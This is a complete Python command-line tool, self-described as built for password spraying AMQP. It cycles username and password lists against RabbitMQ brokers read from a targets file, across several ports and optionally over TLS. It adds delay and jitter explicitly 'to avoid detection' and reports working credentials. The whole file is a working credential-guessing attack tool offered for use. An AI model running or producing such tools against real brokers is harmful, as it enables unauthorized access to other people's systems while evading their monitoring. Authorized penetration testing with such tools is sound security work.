#!/usr/bin/env python3

# Tool built for password spraying AMQP

import sys

# --- Dependency check -----------------------------------------------------------
# Maps module name -> (pip package name, apt package name)
_REQUIRED = {
    "pika": ("pika", "python3-pika"),
}

_missing = []
for _mod, (_pip, _apt) in _REQUIRED.items():
    try:
        __import__(_mod)
    except ImportError:
        _missing.append((_mod, _pip, _apt))

if _missing:
    print("[!] Missing required library/libraries. Install them and re-run:\n")
    for _mod, _pip, _apt in _missing:
        print(f"    {_mod}")
        print(f"      pip  :  pip install {_pip}")
        print(f"      apt  :  sudo apt install {_apt}\n")
    sys.exit(1)
# -------------------------------------------------------------------------------

import argparse
import time
import random
import pika
import ssl

DEFAULT_PORT = 5672

def try_login(host, port, username, password, vhost="/", use_ssl=False, timeout=5):
    credentials = pika.PlainCredentials(username, password)

    params = pika.ConnectionParameters(
        host=host,
        port=port,
        virtual_host=vhost,
        credentials=credentials,
        socket_timeout=timeout,
        blocked_connection_timeout=timeout,
        connection_attempts=1,
        retry_delay=0,
        ssl_options=pika.SSLOptions(ssl.create_default_context()) if use_ssl else None,
    )

    try:
        conn = pika.BlockingConnection(params)
        conn.close()
        return True, None
    except Exception as e:
        return False, str(e)

def load_list(path):
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [x.strip() for x in f if x.strip()]

def parse_target(line):
    """
    Supports:
      host
      host:port
    """
    if ":" in line:
        host, port = line.rsplit(":", 1)
        try:
            return host, int(port), True  # True = explicit port provided
        except ValueError:
            return line, None, False
    return line, None, False

def main():
    ap = argparse.ArgumentParser(
        description="RabbitMQ / AMQP credential tester — attempts logins against one or more "
                    "AMQP brokers using a list of usernames and passwords.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
examples:
  # Single target, single credential pair
  %(prog)s --targets hosts.txt --user guest --password guest

  # Multiple targets from file, credential lists, 1-second delay
  %(prog)s --targets hosts.txt --users users.txt --passwords passwords.txt --delay 1.0

  # Override port, use TLS, stop as soon as one login succeeds
  %(prog)s --targets hosts.txt --ports 5671 --users users.txt --passwords passwords.txt --ssl --stop-on-success

  # Spray across multiple ports with jitter to avoid detection
  %(prog)s --targets hosts.txt --ports 5672,5671 --users users.txt --passwords passwords.txt --delay 0.5 --jitter 0.3

  # Cap total attempts and use a non-default vhost
  %(prog)s --targets hosts.txt --user admin --passwords passwords.txt --vhost myapp --max-attempts 50

targets file format:
  One entry per line. Each entry can be a bare hostname/IP or host:port.
      192.168.1.10
      rabbitmq.example.com
      10.0.0.5:5672
"""
    )

    # ------------------------------------------------------------------ targets
    ap.add_argument(
        "--targets",
        required=True,
        metavar="FILE",
        help="Path to a file containing target hosts, one per line. "
             "Each line may be a hostname/IP or hostname:port. "
             "Example: hosts.txt"
    )
    ap.add_argument(
        "--ports",
        metavar="PORTS",
        help="Comma-separated list of ports to try on every target that does NOT "
             "already include a port in the targets file. "
             "Defaults to %(default)s if omitted. "
             "Example: --ports 5672,5671",
    )
    ap.add_argument(
        "--vhost",
        default="/",
        metavar="VHOST",
        help="AMQP virtual host to authenticate against. "
             "Defaults to '/' (the RabbitMQ default vhost). "
             "Example: --vhost myapp"
    )

    # ------------------------------------------------------------------ users
    user_group = ap.add_argument_group(
        "users (provide exactly one)"
    )
    user_ex = user_group.add_mutually_exclusive_group(required=False)
    user_ex.add_argument(
        "--users",
        metavar="FILE",
        help="Path to a file containing usernames, one per line. "
             "Example: --users users.txt"
    )
    user_ex.add_argument(
        "--user",
        metavar="USERNAME",
        help="A single username to test. "
             "Example: --user guest"
    )

    # ------------------------------------------------------------------ passwords
    pass_group = ap.add_argument_group(
        "passwords (provide exactly one)"
    )
    pass_ex = pass_group.add_mutually_exclusive_group(required=False)
    pass_ex.add_argument(
        "--passwords",
        metavar="FILE",
        help="Path to a file containing passwords, one per line. "
             "Example: --passwords passwords.txt"
    )
    pass_ex.add_argument(
        "--password",
        metavar="PASSWORD",
        help="A single password to test. "
             "Example: --password guest"
    )

    # ------------------------------------------------------------------ timing
    timing_group = ap.add_argument_group("timing and throttling")
    timing_group.add_argument(
        "--delay",
        type=float,
        default=0.5,
        metavar="SECONDS",
        help="Fixed delay in seconds between each login attempt. "
             "Increase this to reduce noise and avoid account lockouts. "
             "Defaults to 0.5. "
             "Example: --delay 1.0"
    )
    timing_group.add_argument(
        "--jitter",
        type=float,
        default=0.0,
        metavar="SECONDS",
        help="Maximum random extra delay added on top of --delay per attempt. "
             "A random value between 0 and JITTER is chosen each time. "
             "Defaults to 0 (no jitter). "
             "Example: --jitter 0.3"
    )
    timing_group.add_argument(
        "--timeout",
        type=float,
        default=5.0,
        metavar="SECONDS",
        help="Socket / connection timeout in seconds for each attempt. "
             "Defaults to 5.0. "
             "Example: --timeout 3.0"
    )
    timing_group.add_argument(
        "--max-attempts",
        type=int,
        default=0,
        metavar="N",
        help="Stop after N total login attempts across all targets. "
             "0 means unlimited (default). "
             "Example: --max-attempts 100"
    )

    # ------------------------------------------------------------------ misc
    misc_group = ap.add_argument_group("connection options")
    misc_group.add_argument(
        "--ssl",
        action="store_true",
        help="Use TLS/SSL for the AMQP connection (AMQPS). "
             "Typically used with port 5671."
    )
    misc_group.add_argument(
        "--stop-on-success",
        action="store_true",
        help="Exit immediately after the first successful login is found."
    )

    args = ap.parse_args()

    # ----------------------------
    # Resolve users
    # ----------------------------
    if args.user:
        users = [args.user]
    elif args.users:
        users = load_list(args.users)
    else:
        print("[!] No user or user file provided (use --user or --users)")
        return 1

    # ----------------------------
    # Resolve passwords
    # ----------------------------
    if args.password:
        passwords = [args.password]
    elif args.passwords:
        passwords = load_list(args.passwords)
    else:
        print("[!] No password or password file provided (use --password or --passwords)")
        return 1

    # ----------------------------
    # Targets
    # ----------------------------
    targets_raw = load_list(args.targets)

    cli_ports = None
    if args.ports:
        cli_ports = [int(p.strip()) for p in args.ports.split(",") if p.strip()]

    attempts = 0

    for line in targets_raw:
        host, port, has_port = parse_target(line)

        if has_port and port:
            ports_to_try = [port]
        elif cli_ports:
            ports_to_try = cli_ports
        else:
            ports_to_try = [DEFAULT_PORT]

        for p in ports_to_try:
            print(f"\n[*] Testing target {host}:{p}")

            for u in users:
                for pw in passwords:

                    if args.max_attempts and attempts >= args.max_attempts:
                        print("[!] Max attempts reached")
                        return 0

                    ok, err = try_login(
                        host, p, u, pw,
                        vhost=args.vhost,
                        use_ssl=args.ssl,
                        timeout=args.timeout
                    )

                    attempts += 1

                    if ok:
                        print(f"[+] SUCCESS {host}:{p} {u}:{pw}")
                        if args.stop_on_success:
                            return 0
                    else:
                        print(f"[-] FAIL    {host}:{p} {u}:{pw}")

                    sleep_for = args.delay + (random.uniform(0, args.jitter) if args.jitter else 0)
                    time.sleep(sleep_for)

    print(f"\n[*] Done. Total attempts: {attempts}")
    return 0

if __name__ == "__main__":
    sys.exit(main())
